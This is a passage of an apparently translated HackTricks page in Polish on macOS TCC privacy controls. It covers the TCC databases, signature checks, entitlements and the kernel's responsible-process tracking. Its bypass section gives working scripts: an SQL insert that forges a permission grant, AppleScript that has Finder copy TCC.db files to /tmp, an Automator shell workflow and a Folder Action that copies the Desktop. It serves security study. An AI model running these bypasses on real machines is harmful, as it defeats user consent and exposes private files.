# macOS TCC

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>**Podstawowe informacje**

**TCC (Transparency, Consent, and Control)** to mechanizm bezpieczeństwa regulujący uprawnienia aplikacji. Jego głównym zadaniem jest ochrona wrażliwych zasobów, takich jak **usługi lokalizacyjne, kontakty, zdjęcia, mikrofon, kamera, funkcje dostępności i pełny dostęp do dysku**. Wymagając wyraźnej zgody użytkownika przed przyznaniem aplikacji dostępu do tych zasobów, TCC zwiększa prywatność i kontrolę użytkowników nad ich danymi.

Użytkownicy stykają się z TCC, gdy aplikacje żądają dostępu do chronionych zasobów. Pojawia się wtedy monit umożliwiający **zezwolenie na dostęp lub odmówienie go**. Ponadto TCC uwzględnia bezpośrednie działania użytkownika, takie jak **przeciąganie i upuszczanie plików do aplikacji**, aby przyznać dostęp do konkretnych plików. Dzięki temu aplikacje mają dostęp tylko do tego, na co wyraźnie zezwolono.

![Przykład monitu TCC](https://rainforest.engineering/images/posts/macos-tcc/tcc-prompt.png?1620047855)

Za obsługę **TCC** odpowiada **demon** znajdujący się w `/System/Library/PrivateFrameworks/TCC.framework/Support/tccd` i skonfigurowany w `/System/Library/LaunchDaemons/com.apple.tccd.system.plist` (rejestrujący usługę Mach `com.apple.tccd.system`).

Dla każdego zalogowanego użytkownika działa **tccd w trybie użytkownika**, zdefiniowany w `/System/Library/LaunchAgents/com.apple.tccd.plist` i rejestrujący usługi Mach `com.apple.tccd` oraz `com.apple.usernotifications.delegate.com.apple.tccd`.

Tutaj widać tccd działający jako system i jako użytkownik:

```bash
ps -ef | grep tcc
    0   374     1   0 Thu07PM ??         2:01.66 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd system
  501 63079     1   0  6:59PM ??         0:01.95 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd
```

Uprawnienia są **dziedziczone z aplikacji nadrzędnej**, a **uprawnienia** są **śledzone** na podstawie **Bundle ID** i **Developer ID**.

### <span class="translation-source-anchor" id="tcc-databases"></span>Bazy danych TCC

Udzielone zgody i odmowy są następnie przechowywane w kilku bazach danych TCC:

- Ogólnosystemowa baza danych w **`/Library/Application Support/com.apple.TCC/TCC.db`** .
  - Ta baza danych jest **chroniona przez SIP**, więc zapis do niej wymaga obejścia SIP.
- Baza danych TCC użytkownika **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`** przechowuje preferencje poszczególnych użytkowników.
  - Ta baza danych jest chroniona, więc zapisywać do niej mogą tylko procesy z wysokimi uprawnieniami TCC, takimi jak Full Disk Access (ale nie jest chroniona przez SIP).

> [!WARNING]
> Powyższe bazy danych są również **chronione przez TCC przed odczytem**. Dlatego **nie będzie można odczytać** bazy danych TCC zwykłego użytkownika, chyba że odczytu dokonuje proces z odpowiednimi uprawnieniami TCC.
>
> Pamiętaj jednak, że proces z tak wysokimi uprawnieniami (jak **FDA** lub **`kTCCServiceEndpointSecurityClient`**) będzie mógł zapisywać do bazy danych TCC użytkowników.

- Istnieje **trzecia** baza danych TCC w **`/var/db/locationd/clients.plist`**, która wskazuje klientów uprawnionych do **dostępu do usług lokalizacji**.
- **`/Library/Application Support/com.apple.TCC/REG.db`** zawiera zarejestrowane ścieżki do baz danych TCC. Podstawiona baza danych użytkownika może zostać odrzucona, jeśli nie jest zarejestrowana; sama znajomość tej ścieżki nie daje dostępu do żadnej z baz danych.<sup>[[6]](#references)</sup>
- **`/Library/Application Support/com.apple.TCC/MDMOverrides.plist`** zawiera decyzje zarządzanej polityki Privacy Preferences Policy Control (PPPC). Sprawdź ją, gdy aplikacja ma zgodę przyznaną przez tę politykę, której nie ma w zwykłych wierszach `access`.<sup>[[7]](#references)</sup>
- Plik **`/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist`**, chroniony przez SIP (ale dostępny do odczytu dla każdego), zawiera listę dozwolonych aplikacji wymagających wyjątku TCC.

> [!TIP]
> Baza danych TCC w **iOS** znajduje się w **`/private/var/mobile/Library/TCC/TCC.db`**

> [!TIP]
> **Interfejs centrum powiadomień** może wprowadzać **zmiany w systemowej bazie danych TCC**:
>
> ```bash
> codesign -dv --entitlements :- /System/Library/PrivateFrameworks/TCC.framework/> Support/tccd
> [..]
> com.apple.private.tcc.manager
> com.apple.rootless.storage.TCC
> ```
>
> Użytkownicy mogą jednak **zresetować reguły** za pomocą narzędzia wiersza poleceń **`tccutil`**; nie ma ono udokumentowanej operacji odpytywania.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="query-the-databases"></span>Odpytywanie baz danych

{{#tabs}}
{{#tab name="user DB"}}

```bash
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}

{{#tab name="system DB"}}

```bash
sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Get all FDA
sqlite> select service, client, auth_value, auth_reason from access where service = "kTCCServiceSystemPolicyAllFiles" and auth_value=2;

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}
{{#endtabs}}

> [!TIP]
> Sprawdzając obie bazy danych, możesz ustalić, na które uprawnienia aplikacja uzyskała zgodę, których jej odmówiono, a o które jeszcze nie poprosiła (poprosi o nie przy próbie użycia).

- **`service`** to zapis tekstowy **uprawnienia** TCC
- **`client`** to **identyfikator pakietu** lub **ścieżka do pliku binarnego** aplikacji, której dotyczą uprawnienia
- **`client_type`** wskazuje, czy jest to identyfikator pakietu (0), czy ścieżka bezwzględna (1)

<details>

<summary>Jak uruchomić, jeśli jest to ścieżka bezwzględna</summary>

Wystarczy wykonać **`launctl load you_bin.plist`**, używając pliku plist, takiego jak ten:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <!-- Label for the job -->
    <key>Label</key>
    <string>com.example.yourbinary</string>

    <!-- The path to the executable -->
    <key>Program</key>
    <string>/path/to/binary</string>

    <!-- Arguments to pass to the executable (if any) -->
    <key>ProgramArguments</key>
    <array>
        <string>arg1</string>
        <string>arg2</string>
    </array>

    <!-- Run at load -->
    <key>RunAtLoad</key>
    <true/>

    <!-- Keep the job alive, restart if necessary -->
    <key>KeepAlive</key>
    <true/>

    <!-- Standard output and error paths (optional) -->
    <key>StandardOutPath</key>
    <string>/tmp/YourBinary.stdout</string>
    <key>StandardErrorPath</key>
    <string>/tmp/YourBinary.stderr</string>
</dict>
</plist>
```

</details>

- **`auth_value`** może mieć różne wartości: denied(0), unknown(1), allowed(2) lub limited(3).
- **`auth_reason`** może przyjmować następujące wartości: Error(1), User Consent(2), User Set(3), System Set(4), Service Policy(5), MDM Policy(6), Override Policy(7), Missing usage string(8), Prompt Timeout(9), Preflight Unknown(10), Entitled(11), App Type Policy(12).
- Pole **csreq** służy do określenia, jak zweryfikować plik wykonywalny przed jego uruchomieniem i przyznaniem mu uprawnień TCC:

```bash
# Query to get cserq in printable hex
select service, client, hex(csreq) from access where auth_value=2;

# To decode it (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
BLOB="FADE0C000000003000000001000000060000000200000012636F6D2E6170706C652E5465726D696E616C000000000003"
echo "$BLOB" | xxd -r -p > terminal-csreq.bin
csreq -r- -t < terminal-csreq.bin

# To create a new one (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
REQ_STR=$(codesign -d -r- /Applications/Utilities/Terminal.app/ 2>&1 | awk -F ' => ' '/designated/{print $2}')
echo "$REQ_STR" | csreq -r- -b /tmp/csreq.bin
REQ_HEX=$(xxd -p /tmp/csreq.bin  | tr -d '\n')
echo "X'$REQ_HEX'"
```

- Aby uzyskać więcej informacji o **innych polach** tabeli, [**zajrzyj do tego wpisu na blogu**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive).<sup>[[1]](#references)</sup>

Możesz również sprawdzić **uprawnienia już przyznane** aplikacjom w `System Preferences --> Security & Privacy --> Privacy --> Files and Folders`.

> [!TIP]
> Użytkownicy mogą **zresetować** reguły za pomocą **`tccutil`**, ale aby sprawdzić przyznane uprawnienia, muszą przeanalizować bazy danych.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="reset-tcc-permissions"></span>Resetowanie uprawnień TCC

```bash
# You can reset all the permissions given to an application with
tccutil reset All app.some.id

# Reset the permissions granted to all apps
tccutil reset All
```

#### <span class="translation-source-anchor" id="identify-apple-events-sender-and-target-grants"></span>Zidentyfikuj nadawcę i odbiorcę uprawnień Apple Events

Uprawnienie do automatyzacji jest decyzją **dotyczącą relacji nadawca–odbiorca**, a nie zgodą na sterowanie każdą aplikacją. Mając dostęp do bazy danych użytkownika, wylicz dozwolone pary nadawca–odbiorca przed wypróbowaniem opisanych poniżej procedur [Apple Events](macos-apple-events.md) lub Findera. `csreq` identyfikuje nadawcę, a `indirect_object_code_identity` odbiorcę; zdekoduj każdy blob o wartości innej niż null metodą `csreq` opisaną powyżej.<sup>[[1]](#references)</sup>

```bash
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT client, indirect_object_identifier AS target, \
          hex(csreq) AS sender_req, \
          hex(indirect_object_code_identity) AS target_req \
   FROM access WHERE service='kTCCServiceAppleEvents' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="tcc-signature-checks"></span>Kontrole podpisów TCC

**Baza danych** TCC przechowuje **Bundle ID** aplikacji, ale **przechowuje** również **informacje** o jej **podpisie**, aby **mieć pewność**, że aplikacja prosząca o uprawnienie jest właściwą aplikacją.

```bash
# From sqlite
sqlite> select service, client, hex(csreq) from access where auth_value=2;
#Get csreq

# From bash
echo FADE0C00000000CC000000010000000600000007000000060000000F0000000E000000000000000A2A864886F763640601090000000000000000000600000006000000060000000F0000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A364E33385657533542580000000000020000001572752E6B656570636F6465722E54656C656772616D000000 | xxd -r -p - > /tmp/telegram_csreq.bin
## Get signature checks
csreq -t -r /tmp/telegram_csreq.bin
(anchor apple generic and certificate leaf[field.1.2.840.113635.100.6.1.9] /* exists */ or anchor apple generic and certificate 1[field.1.2.840.113635.100.6.2.6] /* exists */ and certificate leaf[field.1.2.840.113635.100.6.1.13] /* exists */ and certificate leaf[subject.OU] = "6N38VWS5BX") and identifier "ru.keepcoder.Telegram"
```

> [!WARNING]
> Dlatego inne aplikacje o tej samej nazwie i tym samym identyfikatorze pakietu nie będą mogły korzystać z uprawnień przyznanych pozostałym aplikacjom.

### <span class="translation-source-anchor" id="entitlements--tcc-permissions"></span>Entitlements i uprawnienia TCC

Zgoda TCC nie znosi ograniczeń **App Sandbox**. Klient kamery działający w piaskownicy potrzebuje `com.apple.security.device.camera`; Apple udostępnia tę możliwość również aplikacjom korzystającym z Hardened Runtime. Żaden z tych entitlementów nie zastępuje osobnej prośby o zgodę użytkownika. Nie traktuj entitlementu piaskownicy jako bezwarunkowego wymogu dla każdego procesu działającego poza piaskownicą. Gdy żądanie się nie powiedzie, sprawdź zarówno entitlementy pliku wykonywalnego, jak i aplikację odpowiedzialną za żądanie.<sup>[[8]](#references)[[9]](#references)</sup>

Entitlementy są plikami plist i stanowią część podpisu kodu. Są dodatkowo uwzględniane w jego haszu za pośrednictwem specjalnych slotów; może je odczytywać zarówno kod jądra działający w jądrze, jak i kod działający w trybie użytkownika za pomocą `csops(#169)` lub `csops_audittoken(#170)`.

Jednak aby aplikacje mogły uzyskać **dostęp** do **niektórych folderów użytkownika**, takich jak `~/Desktop`, `~/Downloads` i `~/Documents`, **nie potrzebują** żadnych konkretnych **entitlementów**. System obsłuży dostęp w sposób przezroczysty i w razie potrzeby **poprosi użytkownika o zgodę**.

- [https://newosxbook.com/ent.php](https://newosxbook.com/ent.php)

Aplikacje Apple **nie będą wyświetlać próśb o zgodę**. Mają **z góry przyznane uprawnienia** na swojej liście **entitlementów**, co oznacza, że **nigdy nie wyświetlą okna dialogowego** **ani** nie pojawią się w żadnej z **baz danych TCC**. Na przykład:

```bash
codesign -dv --entitlements :- /System/Applications/Calendar.app
[...]
<key>com.apple.private.tcc.allow</key>
<array>
    <string>kTCCServiceReminders</string>
    <string>kTCCServiceCalendar</string>
    <string>kTCCServiceAddressBook</string>
</array>
```

Dzięki temu Calendar nie będzie prosić użytkownika o dostęp do przypomnień, kalendarza i książki adresowej.

> [!TIP]
> Oprócz oficjalnej dokumentacji dotyczącej uprawnień można też znaleźć nieoficjalne **interesujące informacje o uprawnieniach na stronie** [**https://newosxbook.com/ent.jl**](https://newosxbook.com/ent.jl)

Niektóre uprawnienia TCC to: kTCCServiceAppleEvents, kTCCServiceCalendar, kTCCServicePhotos... Nie istnieje publiczna lista definiująca je wszystkie, ale możesz sprawdzić tę [**listę znanych uprawnień**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive#service).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="sensitive-unprotected-places"></span>Wrażliwe miejsca pozbawione ochrony

- $HOME (sam katalog)
- $HOME/.ssh, $HOME/.aws itd.
- /tmp

### <span class="translation-source-anchor" id="user-intent--comapplemacl"></span>Intencja użytkownika / com.apple.macl

Jak wspomniano wcześniej, można **przyznać aplikacji dostęp do pliku, przeciągając go i upuszczając na aplikację**. Ten dostęp nie zostanie zapisany w żadnej bazie danych TCC, lecz jako **rozszerzony** **atrybut pliku**. Atrybut ten będzie **przechowywać UUID** aplikacji, której przyznano dostęp:<sup>[[2]](#references)</sup>

```bash
xattr Desktop/private.txt
com.apple.macl

# Check extra access to the file
## Script from https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command
macl_read Desktop/private.txt
Filename,Header,App UUID
"Desktop/private.txt",0300,769FD8F1-90E0-3206-808C-A8947BEBD6C3

# Get the UUID of the app
otool -l /System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal| grep uuid
    uuid 769FD8F1-90E0-3206-808C-A8947BEBD6C3
```

> [!TIP]
> Ciekawe, że atrybutem **`com.apple.macl`** zarządza **Sandbox**, a nie tccd.
>
> Zwróć też uwagę, że jeśli przeniesiesz plik, który pozwala na użycie UUID aplikacji na Twoim komputerze, na inny komputer, nie zapewni to dostępu do tej aplikacji, ponieważ ta sama aplikacja będzie tam miała inne UID.

Atrybutu rozszerzonego `com.apple.macl` **nie można usunąć** tak jak innych atrybutów rozszerzonych, ponieważ **chroni go SIP**. Jednak, jak [**wyjaśniono w tym artykule**](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/), można go wyłączyć przez **spakowanie** pliku do archiwum ZIP, **usunięcie** go i **rozpakowanie** z archiwum.<sup>[[3]](#references)</sup>






## <span class="translation-source-anchor" id="xnu-responsible-process-mechanism"></span>Mechanizm procesu odpowiedzialnego w XNU

W systemach macOS/iOS mechanizm **procesu odpowiedzialnego** jest kluczową funkcją bezpieczeństwa, której framework **TCC (Transparency, Consent, and Control)** oraz inne systemy zabezpieczeń używają do śledzenia, który proces ostatecznie odpowiada za działanie, nawet gdy po drodze występuje łańcuch procesów potomnych.

Gdy TCC sprawdza uprawnienia (np. do kamery, mikrofonu lub lokalizacji), nie zawsze sprawdza proces, który bezpośrednio wysyła żądanie. Zamiast tego sprawdza **proces odpowiedzialny** — zwykle aplikację z interfejsem graficznym, która zainicjowała działanie, nawet jeśli samo żądanie pochodzi od procesu pomocniczego lub demona.

Aby ustalić, której aplikacji faktycznie przypisano żądanie, śledź komunikaty `AttributionChain` z TCC podczas wywoływania chronionej operacji. Jest to bardziej wiarygodne niż przyznanie uprawnienia pomocniczemu plikowi wykonywalnemu tylko dlatego, że to on wykonał wywołanie API. Porównaj zgłoszoną tożsamość z identyfikatorem pakietu lub ścieżką oraz wymaganiami dotyczącymi podpisu w odpowiednim wierszu `access`.<sup>[[10]](#references)</sup>

```bash
log stream --debug --predicate 'subsystem == "com.apple.TCC" AND eventMessage BEGINSWITH "AttributionChain"'
```

<details>
<summary>Jak ustawiany jest proces odpowiedzialny</summary>

### <span class="translation-source-anchor" id="process-structure-fields"></span>Pola struktury procesu

Każdy proces w XNU przechowuje dwa kluczowe identyfikatory UUID:

```c
// From bsd/sys/proc_internal.h
struct proc {
    // ...
    pid_t   p_responsible_pid;          // PID of the responsible process
    uint8_t p_uuid[16];                 // UUID from LC_UUID load command (self)
    uint8_t p_responsible_uuid[16];     // UUID of pid responsible for this process
    // ...
};
```

- **`p_uuid`**: UUID samego procesu (z polecenia ładowania `LC_UUID` w jego pliku binarnym Mach-O)
- **`p_responsible_pid`**: PID procesu odpowiedzialnego
- **`p_responsible_uuid`**: UUID procesu odpowiedzialnego (pozostaje dostępny nawet po zakończeniu tego procesu)

### <span class="translation-source-anchor" id="how-responsible-process-is-set"></span>Jak ustawiany jest proces odpowiedzialny

1. **Podczas tworzenia procesu (fork)**

Gdy nowy proces jest tworzony za pomocą `fork()` lub `posix_spawn()`, proces odpowiedzialny jest dziedziczony po procesie nadrzędnym (wywołanie systemowe `exec()` ponownie wykorzystuje istniejącą strukturę `proc`, więc ten krok nie jest tam powtarzany):

**Lokalizacja**: `bsd/kern/kern_fork.c:1053`

```c
// In fork1_internal() - called during all process creation
proc_set_responsible_pid(child_proc, parent_proc->p_responsible_pid);
```

**Kluczowe kwestie:**
- Procesy potomne **dziedziczą** `p_responsible_pid` procesu nadrzędnego
- Tworzy to **łańcuch odpowiedzialności** w hierarchii procesów
- Proces odpowiedzialny zazwyczaj wskazuje na pierwotną aplikację z interfejsem graficznym

2. **Główna funkcja: `proc_set_responsible_pid()`**

**Lokalizacja**: `bsd/kern/kern_proc.c:4817-4831`

```c
void
proc_set_responsible_pid(proc_t target_proc, pid_t responsible_pid)
{
    target_proc->p_responsible_pid = responsible_pid;
    
    if (responsible_pid >= 0) {
        proc_t responsible_proc = proc_find(responsible_pid);
        if (responsible_proc != PROC_NULL) {
            // Copy the responsible process's UUID for persistent identification
            proc_getexecutableuuid(responsible_proc, 
                target_proc->p_responsible_uuid, 
                sizeof(target_proc->p_responsible_uuid));
            proc_rele(responsible_proc);
        }
    }
    return;
}
```

**Co robi ta funkcja:**
1. **Ustawia PID procesu odpowiedzialnego** w procesie docelowym
2. **Wyszukuje proces odpowiedzialny** za pomocą `proc_find()` (zwiększa licznik referencji)
3. **Kopiuje UUID** z `p_uuid` procesu odpowiedzialnego do `p_responsible_uuid` procesu docelowego
4. **Zwalnia referencję** za pomocą `proc_rele()` (zmniejsza licznik referencji)

3. **Dlaczego przechowywać zarówno PID, jak i UUID?**

Przechowywanie obu wartości rozwiązuje istotny problem:

| Pole | Cel | Problem | Rozwiązanie |
|-------|---------|---------|----------|
| `p_responsible_pid` | Szybkie wyszukiwanie bieżącego procesu | PID może zostać ponownie użyty po zakończeniu procesu | Służy do wyszukiwania aktywnego procesu |
| `p_responsible_uuid` | Trwała identyfikacja | Zachowuje ważność po zakończeniu procesu | Służy do kontroli bezpieczeństwa i audytu |

**Problem**: Jeśli proces odpowiedzialny zakończy się przed procesem potomnym, jego PID może zostać ponownie użyty i przypisany zupełnie innemu procesowi.

**Rozwiązanie**: UUID jest niezmienny i jednoznacznie identyfikuje konkretny plik binarny, który był odpowiedzialny, nawet po zakończeniu jego działania.

### <span class="translation-source-anchor" id="process-creation-flow"></span>Przebieg tworzenia procesu

```
┌─────────────────────────────────────────────────────────────┐
│ Parent Process (e.g., Safari)                               │
│ p_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81              │
│ p_responsible_pid: 1234 (points to itself)                 │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
└─────────────────────┬───────────────────────────────────────┘
                      │
                      │ fork() / posix_spawn()
                      ▼
         ┌────────────────────────────┐
         │ kern_fork.c:fork1_internal │
         │                            │
         │ proc_set_responsible_pid(  │
         │   child_proc,              │
         │   parent->p_responsible_pid│
         │ );                         │
         └────────────┬───────────────┘
                      │
                      ▼
         ┌────────────────────────────┐
         │ proc_set_responsible_pid() │
         │                            │
         │ 1. Set p_responsible_pid   │
         │ 2. Find responsible proc   │
         │ 3. Copy UUID               │
         │ 4. Release reference       │
         └────────────┬───────────────┘
                      │
                      ▼
┌─────────────────────────────────────────────────────────────┐
│ Child Process (e.g., SafariHelper)                          │
│ p_uuid: B266C9DD-8E3F-4AAA-9F1E-71D2E3CDEF82              │
│ p_responsible_pid: 1234 (inherited from parent)            │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
│                     (copied from Safari)                    │
└─────────────────────────────────────────────────────────────┘
```

### <span class="translation-source-anchor" id="uuid-source-lc_uuid-load-command"></span>Źródło UUID: polecenie ładowania LC_UUID

UUID przechowywany w `p_uuid` pochodzi z **polecenia ładowania `LC_UUID` pliku wykonywalnego Mach-O**:

1. **Czas kompilacji**

```bash
# When linking, the linker (ld) generates a unique UUID
$ ld -o myapp myapp.o
# Embedded in the Mach-O binary as LC_UUID load command
```

2. **Czas wykonania**

**Lokalizacja**: `bsd/kern/mach_loader.c:2393-2413`

```c
static load_return_t
load_uuid(struct uuid_command *uulp, char *command_end, load_result_t *result)
{
    if ((uulp->cmdsize < sizeof(struct uuid_command)) ||
        (((char *)uulp + sizeof(struct uuid_command)) > command_end)) {
        return LOAD_BADMACHO;
    }

    // Extract UUID from LC_UUID load command
    memcpy(&result->uuid[0], &uulp->uuid[0], sizeof(result->uuid));
    return LOAD_SUCCESS;
}
```

3. **Przechowywane w strukturze procesu**

**Lokalizacja**: `bsd/kern/kern_exec.c:2281`

```c
// After loading the Mach-O binary during exec()
proc_setexecutableuuid(p, &load_result.uuid[0]);
```

**Lokalizacja**: `bsd/kern/kern_proc.c:1912-1915`

```c
void
proc_setexecutableuuid(proc_t p, const unsigned char *uuid)
{
    memcpy(p->p_uuid, uuid, sizeof(p->p_uuid));
}
```
</details>


## <span class="translation-source-anchor" id="tcc-privesc--bypasses"></span>Eskalacja uprawnień i obejścia TCC

### <span class="translation-source-anchor" id="insert-into-tcc"></span>Dodawanie wpisu do TCC

Jeśli w pewnym momencie uda Ci się uzyskać dostęp do zapisu w bazie danych TCC, możesz użyć czegoś takiego jak poniżej, aby dodać wpis (usuń komentarze):

<details>

<summary>Przykład dodawania wpisu do TCC</summary>

```sql
INSERT INTO access (
    service,
    client,
    client_type,
    auth_value,
    auth_reason,
    auth_version,
    csreq,
    policy_id,
    indirect_object_identifier_type,
    indirect_object_identifier,
    indirect_object_code_identity,
    flags,
    last_modified,
    pid,
    pid_version,
    boot_uuid,
    last_reminded
) VALUES (
    'kTCCServiceSystemPolicyDesktopFolder', -- service
    'com.googlecode.iterm2', -- client
    0, -- client_type (0 - bundle id)
    2, -- auth_value  (2 - allowed)
    3, -- auth_reason (3 - "User Set")
    1, -- auth_version (always 1)
    X'FADE0C00000000C40000000100000006000000060000000F0000000200000015636F6D2E676F6F676C65636F64652E697465726D32000000000000070000000E000000000000000A2A864886F7636406010900000000000000000006000000060000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A483756375859565137440000', -- csreq is a BLOB, set to NULL for now
    NULL, -- policy_id
    NULL, -- indirect_object_identifier_type
    'UNUSED', -- indirect_object_identifier - default value
    NULL, -- indirect_object_code_identity
    0, -- flags
    strftime('%s', 'now'), -- last_modified with default current timestamp
    NULL, -- assuming pid is an integer and optional
    NULL, -- assuming pid_version is an integer and optional
    'UNUSED', -- default value for boot_uuid
    strftime('%s', 'now') -- last_reminded with default current timestamp
);
```

</details>

### <span class="translation-source-anchor" id="tcc-payloads"></span>Payloady TCC

Jeśli udało Ci się uzyskać dostęp do aplikacji z pewnymi uprawnieniami TCC, sprawdź poniższą stronę z payloadami TCC, aby je wykorzystać:


{{#ref}}
macos-tcc-payloads.md
{{#endref}}

### Apple Events

Dowiedz się więcej o Apple Events tutaj:


{{#ref}}
macos-apple-events.md
{{#endref}}

### <span class="translation-source-anchor" id="automation-finder-to-fda"></span>Automatyzacja (Finder) prowadząca do FDA\*

Nazwa uprawnienia Automatyzacja w TCC to: **`kTCCServiceAppleEvents`**\
To konkretne uprawnienie TCC wskazuje również **aplikację, którą można kontrolować** w bazie danych TCC (więc uprawnienie nie pozwala kontrolować wszystkiego).

**Finder** to aplikacja, która **zawsze ma FDA** (nawet jeśli nie widać tego w interfejsie użytkownika), więc jeśli masz wobec niej uprawnienia do **automatyzacji**, możesz wykorzystać jej uprawnienia, aby **wykonała pewne działania**.\
W tym przypadku Twoja aplikacja potrzebowałaby uprawnienia **`kTCCServiceAppleEvents`** wobec **`com.apple.Finder`**.<sup>[[4]](#references)</sup>

{{#tabs}}
{{#tab name="Steal users TCC.db"}}

```applescript
# This AppleScript will copy the system TCC database into /tmp
osascript<<EOD
tell application "Finder"
    set homeFolder to path to home folder as string
    set sourceFile to (homeFolder & "Library:Application Support:com.apple.TCC:TCC.db") as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}

{{#tab name="Steal systems TCC.db"}}

```applescript
osascript<<EOD
tell application "Finder"
    set sourceFile to POSIX file "/Library/Application Support/com.apple.TCC/TCC.db" as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}
{{#endtabs}}

Opisany wariant zapisu, możliwy, gdy dostępna jest ścieżka Automation do Findera, polega na tym, by Finder **zmienił nazwę katalogu użytkownika `com.apple.TCC`**. Bazę danych znajdującą się pod ścieżką ze zmienioną nazwą kopiowano następnie do katalogu roboczego, tam ją modyfikowano, kopiowano z powrotem i przywracano pierwotną nazwę katalogu. Nowy wiersz `kTCCServiceAppleEvents` musi wskazywać **zarówno** plik binarny wysyłający żądanie, jak i Findera, wraz z wymaganiami dotyczącymi ich kodu; przyznanie uprawnienia nadawcy bez wskazania tożsamości aplikacji docelowej nie jest równoważne. Ta technika zależy od ścieżki, dlatego należy ją sprawdzić w docelowej wersji macOS, zamiast zakładać, że sama automatyzacja Findera pozwala na dowolny zapis do bazy danych.<sup>[[11]](#references)</sup>

> [!WARNING]
> Dzięki temu uprawnieniu możesz **poprosić Findera o dostęp do folderów objętych ograniczeniami TCC** i o przekazanie Ci plików, ale z tego, co wiem, **nie możesz skłonić Findera do wykonania dowolnego kodu**, aby w pełni wykorzystać jego dostęp FDA.
>
> Dlatego nie możesz wykorzystać wszystkich możliwości, jakie daje FDA.

Oto monit TCC służący do uzyskania uprawnień Automation wobec Findera:

<figure><img src="../../../../images/image (27).png" alt="" width="244"><figcaption></figcaption></figure>

> [!CAUTION]
> Zwróć uwagę, że ponieważ aplikacja **Automator** ma uprawnienie TCC **`kTCCServiceAppleEvents`**, może **sterować dowolną aplikacją**, na przykład Finderem. Mając zatem uprawnienie do sterowania Automatorem, można również sterować **Finderem** za pomocą kodu takiego jak poniższy:

<details>

<summary>Uzyskaj powłokę wewnątrz Automatora</summary>

```applescript
osascript<<EOD
set theScript to "touch /tmp/something"

tell application "Automator"
   set actionID to Automator action id "com.apple.RunShellScript"
   tell (make new workflow)
      add actionID to it
      tell last Automator action
         set value of setting "inputMethod" to 1
         set value of setting "COMMAND_STRING" to theScript
      end tell
      execute it
   end tell
   activate
end tell
EOD
# Once inside the shell you can use the previous code to make Finder copy the TCC databases for example and not TCC prompt will appear
```

</details>

To samo dzieje się z **aplikacją Script Editor,** która może sterować Finderem, ale nie można za pomocą AppleScript zmusić jej do wykonania skryptu.

### <span class="translation-source-anchor" id="automation-se-to-some-tcc"></span>Automatyzacja (SE) a niektóre uprawnienia TCC

**System Events może tworzyć akcje folderów, a akcje folderów mogą uzyskiwać dostęp do niektórych folderów chronionych przez TCC** (Desktop, Documents i Downloads), więc skrypt taki jak poniższy może posłużyć do wykorzystania tego zachowania:

```bash
# Create script to execute with the action
cat > "/tmp/script.js" <<EOD
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("cp -r $HOME/Desktop /tmp/desktop");
EOD

osacompile -l JavaScript -o "$HOME/Library/Scripts/Folder Action Scripts/script.scpt" "/tmp/script.js"

# Create folder action with System Events in "$HOME/Desktop"
osascript <<EOD
tell application "System Events"
    -- Ensure Folder Actions are enabled
    set folder actions enabled to true

    -- Define the path to the folder and the script
    set homeFolder to path to home folder as text
    set folderPath to homeFolder & "Desktop"
